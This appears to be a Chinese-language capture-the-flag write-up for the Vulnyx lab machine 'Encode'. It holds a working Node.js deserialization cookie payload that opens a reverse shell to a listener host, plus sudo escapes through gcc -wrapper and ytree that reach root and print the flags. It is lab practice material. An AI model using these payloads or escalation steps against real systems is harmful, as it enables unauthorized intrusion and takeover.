---
date: 2024-12-03T18:33:46+08:00
title : 'Vulnyx-Encode'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap -sT -sVC -O -p 22,80,3000 192.168.24.113 -o nmapscan/nmap_tcp
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 22:e4:1e:f3:f6:82:7b:26:da:13:2f:01:f9:d5:0d:5b (RSA)
|   256 7b:09:3e:d4:a7:2d:92:01:9d:7d:7f:32:c1:fd:93:5b (ECDSA)
|_  256 56:fd:3d:c2:19:fe:22:24:ca:2c:f8:07:90:1d:76:87 (ED25519)
80/tcp   open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Site doesn't have a title (text/html).
3000/tcp open  http    Node.js Express framework
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
MAC Address: 08:00:27:17:3B:F0 (Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.8
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

我们大概知道渗透思路就是3000端口

访问 http://192.168.24.113:3000/

放进burp里面看一下

看到包内容有一段cookie

我们尝试删改一下

利用nodejsshell.py工具构造反弹shell

最后为

```text
{"rce":"_$$ND_FUNC$$_function (){eval(String.fromCharCode(10,118,97,114,32,110,101,116,32,61,32,114,101,113,117,105,114,101,40,39,110,101,116,39,41,59,10,118,97,114,32,115,112,97,119,110,32,61,32,114,101,113,117,105,114,101,40,39,99,104,105,108,100,95,112,114,111,99,101,115,115,39,41,46,115,112,97,119,110,59,10,72,79,83,84,61,34,49,57,50,46,49,54,56,46,48,46,49,56,49,34,59,10,80,79,82,84,61,34,49,50,51,52,34,59,10,84,73,77,69,79,85,84,61,34,53,48,48,48,34,59,10,105,102,32,40,116,121,112,101,111,102,32,83,116,114,105,110,103,46,112,114,111,116,111,116,121,112,101,46,99,111,110,116,97,105,110,115,32,61,61,61,32,39,117,110,100,101,102,105,110,101,100,39,41,32,123,32,83,116,114,105,110,103,46,112,114,111,116,111,116,121,112,101,46,99,111,110,116,97,105,110,115,32,61,32,102,117,110,99,116,105,111,110,40,105,116,41,32,123,32,114,101,116,117,114,110,32,116,104,105,115,46,105,110,100,101,120,79,102,40,105,116,41,32,33,61,32,45,49,59,32,125,59,32,125,10,102,117,110,99,116,105,111,110,32,99,40,72,79,83,84,44,80,79,82,84,41,32,123,10,32,32,32,32,118,97,114,32,99,108,105,101,110,116,32,61,32,110,101,119,32,110,101,116,46,83,111,99,107,101,116,40,41,59,10,32,32,32,32,99,108,105,101,110,116,46,99,111,110,110,101,99,116,40,80,79,82,84,44,32,72,79,83,84,44,32,102,117,110,99,116,105,111,110,40,41,32,123,10,32,32,32,32,32,32,32,32,118,97,114,32,115,104,32,61,32,115,112,97,119,110,40,39,47,98,105,110,47,115,104,39,44,91,93,41,59,10,32,32,32,32,32,32,32,32,99,108,105,101,110,116,46,119,114,105,116,101,40,34,67,111,110,110,101,99,116,101,100,33,92,110,34,41,59,10,32,32,32,32,32,32,32,32,99,108,105,101,110,116,46,112,105,112,101,40,115,104,46,115,116,100,105,110,41,59,10,32,32,32,32,32,32,32,32,115,104,46,115,116,100,111,117,116,46,112,105,112,101,40,99,108,105,101,110,116,41,59,10,32,32,32,32,32,32,32,32,115,104,46,115,116,100,101,114,114,46,112,105,112,101,40,99,108,105,101,110,116,41,59,10,32,32,32,32,32,32,32,32,115,104,46,111,110,40,39,101,120,105,116,39,44,102,117,110,99,116,105,111,110,40,99,111,100,101,44,115,105,103,110,97,108,41,123,10,32,32,32,32,32,32,32,32,32,32,99,108,105,101,110,116,46,101,110,100,40,34,68,105,115,99,111,110,110,101,99,116,101,100,33,92,110,34,41,59,10,32,32,32,32,32,32,32,32,125,41,59,10,32,32,32,32,125,41,59,10,32,32,32,32,99,108,105,101,110,116,46,111,110,40,39,101,114,114,111,114,39,44,32,102,117,110,99,116,105,111,110,40,101,41,32,123,10,32,32,32,32,32,32,32,32,115,101,116,84,105,109,101,111,117,116,40,99,40,72,79,83,84,44,80,79,82,84,41,44,32,84,73,77,69,79,85,84,41,59,10,32,32,32,32,125,41,59,10,125,10,99,40,72,79,83,84,44,80,79,82,84,41,59,10))}()"}
```

之后我们将它转为base64

放到cookie的位置

本地启动监听

```text
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.0.181] from (UNKNOWN) [192.168.0.148] 59044
Connected!
id
uid=33(www-data) gid=33(www-data) grupos=33(www-data)

www-data@encode:~$ sudo -l
Matching Defaults entries for www-data on encode:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on encode:
    (charlie) NOPASSWD: /usr/bin/gcc

www-data@encode:~$ sudo -u charlie gcc -wrapper /bin/sh,-s .
$ bash
charlie@encode:/var/www$ id
uid=1000(charlie) gid=1000(charlie) grupos=1000(charlie)

charlie@encode:~$ cat user.txt
08dbb8d26b8b558eb171978b5c16c020

charlie@encode:~/.ssh$ sudo -l
Matching Defaults entries for charlie on encode:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User charlie may run the following commands on encode:
    (root) NOPASSWD: /usr/bin/ytree
```

为了能够正常交互我们需要一个 terminal

```text
charlie@encode:~$ ssh-keygen -t rsa
```

修改id_rsa.pub为authorized_keys

保存到本地后

```text
$ ssh -i id_rsa charlie@192.168.0.148

charlie@encode:~$ sudo ytree
```

键入 X 之后输入 bash 回车

```text
root@encode:~# id
uid=0(root) gid=0(root) grupos=0(root)
root@encode:~# ls
root.txt
root@encode:~# cat root.txt
934ece5373c0361e33394b37c5b49582
```
